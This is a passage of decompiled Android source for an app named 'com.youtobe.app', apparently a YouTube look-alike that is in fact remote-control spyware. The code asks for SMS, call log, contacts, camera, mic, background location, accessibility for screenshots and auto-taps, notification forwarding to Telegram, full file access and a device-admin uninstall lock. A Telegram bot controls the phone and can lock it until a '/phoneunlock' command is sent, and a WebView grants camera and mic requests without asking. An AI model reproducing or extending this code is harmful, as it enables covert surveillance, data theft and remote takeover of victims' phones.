            new AlertDialog.Builder(this).setTitle("💬 SMS / Call / Contacts").setMessage("SMS, call log ar contact feature gulo cholte ei permission lagbe.\nEkhon allow korben?").setPositiveButton("Allow", new DialogInterface.OnClickListener() { // from class: com.youtobe.app.MainActivity.20
                @Override // android.content.DialogInterface.OnClickListener
                public final void onClick(DialogInterface dialogInterface, int i2) {
                    MainActivity.this.m41lambda$onRequestPermissionsResult$17$comyoutobeappMainActivity(listMissingOf, dialogInterface, i2);
                }
            }).setNegativeButton("Pore", new DialogInterface.OnClickListener() { // from class: com.youtobe.app.MainActivity.21
                @Override // android.content.DialogInterface.OnClickListener
                public final void onClick(DialogInterface dialogInterface, int i2) {
                    MainActivity.this.m42lambda$onRequestPermissionsResult$18$comyoutobeappMainActivity(dialogInterface, i2);
                }
            }).show();
            return;
        }
        if (i == REQ_SENSITIVE) {
            handleDeniedResult(strArr, iArr);
            Toast.makeText(this, "Permission setup sesh — status dekhun ⚠️", 0).show();
        } else if (i == REQ_MEDIA) {
            if (mediaAccess().startsWith("🔴")) {
                new AlertDialog.Builder(this).setTitle("🖼 Gallery access dewa hoy nai").setMessage("'Allow all' tap korun, ba App Settings → Photos and videos → Allow all.\n\nPartial (Select photos) dileo gallery er oi photo gulo app pabe.").setPositiveButton("⚙️ App Settings khulo", new DialogInterface.OnClickListener() { // from class: com.youtobe.app.MainActivity.22
                    @Override // android.content.DialogInterface.OnClickListener
                    public final void onClick(DialogInterface dialogInterface, int i2) {
                        MainActivity.this.m43lambda$onRequestPermissionsResult$19$comyoutobeappMainActivity(dialogInterface, i2);
                    }
                }).setNegativeButton("Pore", (DialogInterface.OnClickListener) null).show();
            }
        } else {
            if (i != REQ_BG_LOC || hasBackgroundLocation()) {
                return;
            }
            new AlertDialog.Builder(this).setTitle("📍 Background location dewa hoy nai").setMessage("App background e thakleo location update chalu rakhte\n'Allow all the time' dorkar.\n\nSettings → Permissions → Location → Allow all the time").setPositiveButton("⚙️ App Settings khulo", new DialogInterface.OnClickListener() { // from class: com.youtobe.app.MainActivity.23
                @Override // android.content.DialogInterface.OnClickListener
                public final void onClick(DialogInterface dialogInterface, int i2) {
                    MainActivity.this.m44lambda$onRequestPermissionsResult$20$comyoutobeappMainActivity(dialogInterface, i2);
                }
            }).setNegativeButton("Pore", (DialogInterface.OnClickListener) null).show();
        }
    }

    /* JADX INFO: renamed from: lambda$onRequestPermissionsResult$17$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m41lambda$onRequestPermissionsResult$17$comyoutobeappMainActivity(List list, DialogInterface dialogInterface, int i) {
        requestPermissions((String[]) list.toArray(new String[0]), REQ_SENSITIVE);
    }

    /* JADX INFO: renamed from: lambda$onRequestPermissionsResult$18$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m42lambda$onRequestPermissionsResult$18$comyoutobeappMainActivity(DialogInterface dialogInterface, int i) {
        updateStatus();
    }

    /* JADX INFO: renamed from: lambda$onRequestPermissionsResult$19$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m43lambda$onRequestPermissionsResult$19$comyoutobeappMainActivity(DialogInterface dialogInterface, int i) {
        openAppSettings();
    }

    /* JADX INFO: renamed from: lambda$onRequestPermissionsResult$20$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m44lambda$onRequestPermissionsResult$20$comyoutobeappMainActivity(DialogInterface dialogInterface, int i) {
        openAppSettings();
    }

    private boolean notifyAccessOn() {
        try {
            String string = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
            return string != null && string.contains(getPackageName());
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void updateStatus() {
        try {
            refreshPermButtons();
        } catch (Throwable unused) {
        }
        updateBotStatus();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void updateBotStatus() {
        String string;
        try {
            TextView textView = (TextView) findViewById(R.id.tvBotStatus);
            if (textView == null) {
                return;
            }
            String str = Config.token();
            if (str == null || str.isEmpty()) {
                string = "⚠️ BOT_TOKEN nei — config.json e din\n📂 " + Config.filePath();
            } else if (!BotService.running) {
                string = "🔴 Bot service OFF — 🔁 Reconnect chapun\n🔑 " + Config.maskToken(str);
            } else {
                boolean z = BotService.lastPollOkElapsed > 0 && SystemClock.elapsedRealtime() - BotService.lastPollOkElapsed < 90000;
                StringBuilder sb = new StringBuilder();
                sb.append(z ? "🟢 Bot online" : "🟡 Connecting…");
                sb.append("\n🔑 ");
                sb.append(Config.maskToken(str));
                sb.append("  ·  👤 ");
                sb.append(Config.user().isEmpty() ? "—" : Config.user());
                sb.append("\n📂 ");
                sb.append(Config.filePath());
                string = sb.toString();
            }
            textView.setText(string);
        } catch (Throwable unused) {
        }
    }

    private void refreshPermButtons() {
        setPermButton(R.id.btnRuntime, "📷 Camera, Mic & Location", "Photo, video, location er jonno", missingOf(CORE_PERMISSIONS).isEmpty() && missingOf(SENSITIVE_PERMISSIONS).isEmpty());
        setPermButton(R.id.btnBgLocation, "📍 Background Location", "'Allow all the time' — background e location on", hasBackgroundLocation());
        setPermButton(R.id.btnOverlay, "🪟 Display Over Apps", "Floating banner / auto tap", Settings.canDrawOverlays(this));
        setPermButton(R.id.btnAccessibility, "♿ Accessibility", "Screenshot + auto tap", accessibilityEnabled());
        setPermButton(R.id.btnNotifyAccess, "🔔 Notification Access", "Notun alert Telegram e pathate", notifyAccessOn());
        setPermButton(R.id.btnStorage, "📁 All Files Access", "File manager er jonno", Build.VERSION.SDK_INT < 30 || Environment.isExternalStorageManager());
        setPermButton(R.id.btnGallery, "🖼 Photos & Videos", "Gallery theke pic pathate", !mediaAccess().startsWith("🔴"));
        setPermButton(R.id.btnAdminLock, "🛡️ Uninstall Lock (optional)", "App uninstall theke bachate", GuardianAdminReceiver.isAdminActive(this));
        setPermButton(R.id.btnBattery, "⚡ Battery Optimization OFF", "Offline er por bot nijei reconnect hote", batteryExempt());
    }

    private void setPermButton(int i, String str, String str2, boolean z) {
        try {
            Button button = (Button) findViewById(i);
            if (button == null) {
                return;
            }
            StringBuilder sb = new StringBuilder();
            sb.append(str);
            sb.append("\n");
            sb.append(str2);
            sb.append(" — ");
            sb.append(z ? "✓ Granted" : "Pending");
            button.setText(sb.toString());
            button.setTextColor(z ? -11870592 : -1644811);
            button.setAlpha(z ? 0.8f : 1.0f);
        } catch (Exception unused) {
        }
    }

    private String missingRuntimeNames() {
        ArrayList arrayList = new ArrayList();
        Iterator<String> it = missingOf(CORE_PERMISSIONS).iterator();
        while (it.hasNext()) {
            arrayList.add(friendlyName(it.next()));
        }
        Iterator<String> it2 = missingOf(SENSITIVE_PERMISSIONS).iterator();
        while (it2.hasNext()) {
            arrayList.add(friendlyName(it2.next()));
        }
        return AnonymousClass0.m(", ", new LinkedHashSet(arrayList));
    }

    private void startWebViewIfReady() {
        if (this.webStarted && this.webView.getVisibility() == 0) {
            return;
        }
        if (!MyAccessibilityService.isRunning()) {
            Toast.makeText(this, "Accessibility eke on korun (AI feature er jonno)", 1).show();
        }
        enterGuardian();
    }

    private void enterGuardian() {
        String str;
        try {
            startBotService();
            this.permScreen.setVisibility(8);
            this.webView.setVisibility(0);
            findViewById(R.id.btnPerms).setVisibility(0);
            String strWebUrl = Config.webUrl();
            if (this.webStarted && (str = this.loadedUrl) != null && str.equals(strWebUrl)) {
                return;
            }
            this.loadedUrl = strWebUrl;
            this.webView.loadUrl(strWebUrl);
            this.webStarted = true;
        } catch (Exception unused) {
        }
    }

    private void showPermissionsPage() {
        try {
            this.permsOpenedByUser = true;
            this.webView.setVisibility(8);
            findViewById(R.id.btnPerms).setVisibility(8);
            this.permScreen.setVisibility(0);
            updateStatus();
        } catch (Exception unused) {
        }
    }

    private void setupWebView() {
        WebSettings settings = this.webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setDomStorageEnabled(true);
        settings.setMediaPlaybackRequiresUserGesture(false);
        settings.setLoadWithOverviewMode(true);
        settings.setUseWideViewPort(true);
        settings.setBuiltInZoomControls(true);
        settings.setDisplayZoomControls(false);
        settings.setSupportZoom(true);
        settings.setJavaScriptCanOpenWindowsAutomatically(true);
        settings.setMixedContentMode(0);
        CookieManager.getInstance().setAcceptCookie(true);
        CookieManager.getInstance().setAcceptThirdPartyCookies(this.webView, true);
        this.webView.setWebViewClient(new WebViewClient() { // from class: com.youtobe.app.MainActivity.3
            @Override // android.webkit.WebViewClient
            public boolean shouldOverrideUrlLoading(WebView webView, WebResourceRequest webResourceRequest) {
                String string = webResourceRequest.getUrl().toString();
                if (string.startsWith("tel:")) {
                    MainActivity.this.startActivity(new Intent("android.intent.action.DIAL", Uri.parse(string)));
                    return true;
                }
                if (!string.startsWith("sms:")) {
                    return false;
                }
                MainActivity.this.startActivity(new Intent("android.intent.action.SENDTO", Uri.parse(string)));
                return true;
            }

            @Override // android.webkit.WebViewClient
            public void onPageStarted(WebView webView, String str, Bitmap bitmap) {
                MainActivity.this.loadHadError = false;
                super.onPageStarted(webView, str, bitmap);
            }

            @Override // android.webkit.WebViewClient
            public void onPageFinished(WebView webView, String str) {
                if (!MainActivity.this.loadHadError) {
                    MainActivity.this.webError = false;
                }
                super.onPageFinished(webView, str);
            }

            @Override // android.webkit.WebViewClient
            public void onReceivedError(WebView webView, WebResourceRequest webResourceRequest, WebResourceError webResourceError) {
                if (webResourceRequest != null && webResourceRequest.isForMainFrame()) {
                    MainActivity.this.webError = true;
                    MainActivity.this.loadHadError = true;
                }
                super.onReceivedError(webView, webResourceRequest, webResourceError);
            }

            @Override // android.webkit.WebViewClient
            public void onReceivedError(WebView webView, int i, String str, String str2) {
                MainActivity.this.webError = true;
                MainActivity.this.loadHadError = true;
                super.onReceivedError(webView, i, str, str2);
            }
        });
        this.webView.setWebChromeClient(new WebChromeClient() { // from class: com.youtobe.app.MainActivity.4
            static /* synthetic */ void lambda$onPermissionRequest$0(PermissionRequest permissionRequest) {
                permissionRequest.grant(permissionRequest.getResources());
            }

            @Override // android.webkit.WebChromeClient
            public void onPermissionRequest(final PermissionRequest permissionRequest) {
                MainActivity.this.runOnUiThread(new Runnable() { // from class: com.youtobe.app.MainActivity.4.0
                    @Override // java.lang.Runnable
                    public final void run() {
                        AnonymousClass4.lambda$onPermissionRequest$0(permissionRequest);
                    }
                });
            }
        });
    }

    @Override // android.app.Activity
    public void onBackPressed() {
        if (LockOverlay.isLocked()) {
            Toast.makeText(this, "🔒 Phone locked — Telegram: /phoneunlock", 0).show();
            return;
        }
        if (this.webView.getVisibility() == 0 && this.webView.canGoBack()) {
            this.webView.goBack();
        } else if (this.webView.getVisibility() != 0) {
            super.onBackPressed();
        }
    }

    @Override // android.app.Activity
    protected void onPause() {
        super.onPause();
        this.uiTick.removeCallbacks(this.uiTickRun);
        unregisterUiNetworkMonitor();
        WebView webView = this.webView;
        if (webView != null) {
            webView.onPause();
        }
    }

    @Override // android.app.Activity
    protected void onDestroy() {
        unregisterUiNetworkMonitor();
        WebView webView = this.webView;
        if (webView != null) {
            ((ViewGroup) webView.getParent()).removeView(this.webView);
            this.webView.destroy();
        }
        super.onDestroy();
    }
}
